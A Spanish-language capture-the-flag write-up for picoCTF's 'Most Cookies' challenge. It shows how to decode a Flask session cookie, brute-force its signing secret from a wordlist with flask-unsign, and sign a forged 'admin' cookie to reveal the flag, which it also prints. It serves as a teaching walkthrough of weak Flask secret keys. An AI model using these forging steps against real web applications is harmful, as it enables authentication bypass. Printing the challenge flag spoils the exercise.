
Bueno este fue complicado unicamente porque parece que se bugueo el lab. Se supone que tiene que dar el codigo fuente para que podamos leer lo que hace la api pero a mi no me lo dieron (sin esto es practicamente imposible a menos que hagamos un tremendo bruteforce), me di cuenta de esto despues de mucho intentar y tener que recurrir a un writeup.

Pero bueno partamos del inicio. Nos muestran una web para buscar cookies. Si revisamos las cookies veremos una 
```
session = eyJ2ZXJ5X2F1dGgiOiJibGFuayJ9.aYizdA.l8XtnT0IiQbCoZrhK1HXovIlZkQ
```

Parece un jwt pero veremos que si lo ponemos en jwt io no sabe que pasa. Si desencodeamos en base 64 la cookie veremos que la primera parte esta en texto plano y el resto no
```
eyJ2ZXJ5X2F1dGgiOiJibGFuayJ9.aYizdA.l8XtnT0IiQbCoZrhK1HXovIlZkQ -> {"very_auth":"blank"}it	|^l*z/"Vd
```

Si leemos bien el ejercicio nos da la pista de " Flask session cookies", si googleamos esto veremos que son unas keys de sesion que genera flask, las mismas se componen de payload.timestamp.firma y usan como metodo de hasheo HMAC tal que
```
firma = HMAC(secret, Base64(payload) + "." + Base64(timestamp))
```

Buscando en google vemos que hay una herramienta de python *flask-unsign*, ejemplos de uso
```
`.``/flask-unsign` `--unsign --cookie` `"eyJ1c2VybmFtZSI6InVzZXIifQ.ZCcxgw.ErdND_UcFZgAm_dt_uBIkUWCRX0"` `--wordlist wordlist.txt`

`[*] Session decodes to: {``'username'``:` `'user'``}`

`[*] Starting brute-forcer with 8 threads..`

`[+] Found secret key after 0 attempts`

`'CHANGEME'`


`.``/flask-unsign` `--sign --cookie` `"{'username': 'admin'}"` `--secret` `'CHANGEME'`

`eyJ1c2VybmFtZSI6ImFkbWluIn0.ZCczqg.M6GtJd39HMB2KZ_K7uu4t4zw9PE`
```

Tambien podriamos utilizar el mismo flask para hacerlo por ejemplo

```
python3 -m venv venv
source venv/bin/activate
pip install flask itsdangerous
python - << 'EOF'
from flask import Flask
from flask.sessions import SecureCookieSessionInterface

app = Flask(__name__)
app.secret_key = "CHANGEME"

payload = {"very_auth": "snickerdoodle"}

s = SecureCookieSessionInterface().get_signing_serializer(app)
print(s.dumps(payload))
EOF
```

Aca utilizamos una virtualizacion de python para no ensuciar el entorno pero no hace falta hacerlo.

Bueno ahora que entendemos como funciona esta cookie podemos ver que es vulnerable a bruteforce si esta mal configurada. 

El problema llego aca. Asumi que al no tener mas informacion la key seria por defecto CHANGEME o ADMIN pero estuve probando y no llegaba a nada. De aca luego de mucha prueba y error acudi a un writeup y vi que te dan el codigo fuente.


```
from flask import Flask, render_template, request, url_for, redirect, make_response, flash, session
import random
app = Flask(__name__)
flag_value = open("./flag").read().rstrip()
title = "Most Cookies"
cookie_names = ["snickerdoodle", "chocolate chip", "oatmeal raisin", "gingersnap", "shortbread", "peanut butter", "whoopie pie", "sugar", "molasses", "kiss", "biscotti", "butter", "spritz", "snowball", "drop", "thumbprint", "pinwheel", "wafer", "macaroon", "fortune", "crinkle", "icebox", "gingerbread", "tassie", "lebkuchen", "macaron", "black and white", "white chocolate macadamia"]
app.secret_key = random.choice(cookie_names)

@app.route("/")
def main():
	if session.get("very_auth"):
		check = session["very_auth"]
		if check == "blank":
			return render_template("index.html", title=title)
		else:
			return make_response(redirect("/display"))
	else:
		resp = make_response(redirect("/"))
		session["very_auth"] = "blank"
		return resp

@app.route("/search", methods=["GET", "POST"])
def search():
	if "name" in request.form and request.form["name"] in cookie_names:
		resp = make_response(redirect("/display"))
		session["very_auth"] = request.form["name"]
		return resp
	else:
		message = "That doesn't appear to be a valid cookie."
		category = "danger"
		flash(message, category)
		resp = make_response(redirect("/"))
		session["very_auth"] = "blank"
		return resp

@app.route("/reset")
def reset():
	resp = make_response(redirect("/"))
	session.pop("very_auth", None)
	return resp

@app.route("/display", methods=["GET"])
def flag():
	if session.get("very_auth"):
		check = session["very_auth"]
		if check == "admin":
			resp = make_response(render_template("flag.html", value=flag_value, title=title))
			return resp
		flash("That is a cookie! Not very special though...", "success")
		return render_template("not-flag.html", title=title, cookie_name=session["very_auth"])
	else:
		resp = make_response(redirect("/"))
		session["very_auth"] = "blank"
		return resp

if __name__ == "__main__":
	app.run()
```

Si lo analizamos veremos al inicio que la key se elige al azar entre estos valores
```
snickerdoodle
chocolate chip
oatmeal raisin
gingersnap
shortbread
peanut butter
whoopie pie
sugar
molasses
kiss
biscotti
butter
spritz
snowball
drop
thumbprint
pinwheel
wafer
macaroon
fortune
crinkle
icebox
gingerbread
tassie
lebkuchen
macaron
black and white
white chocolate macadamia
```

Esto era imposible de saberlo sin ver el codigo. Con esto entonces tratamos de averiguar la key con flask-unsign
Agarramos la key que nos ofrece la pagina web
```
flask-unsign --unsign --cookie "eyJ2ZXJ5X2F1dGgiOiJibGFuayJ9.aYizdA.l8XtnT0IiQbCoZrhK1HXovIlZkQ" --wordlist keys.txt
```

Y en mi caso la key fue pinwheel asi que podemos firmar una cookie con very_auth=admin ya que en el codigo fuente vemos que esa cookie es la que devuelve la flag
```
flask-unsign --sign --cookie "{'very_auth': 'admin'}" --secret pinwheel
```

Con la cookie volvemos a la web, la seteamos y vamos al path /display. Alli veremos la flag


```
picoCTF{cO0ki3s_yum_e45c084f}
```
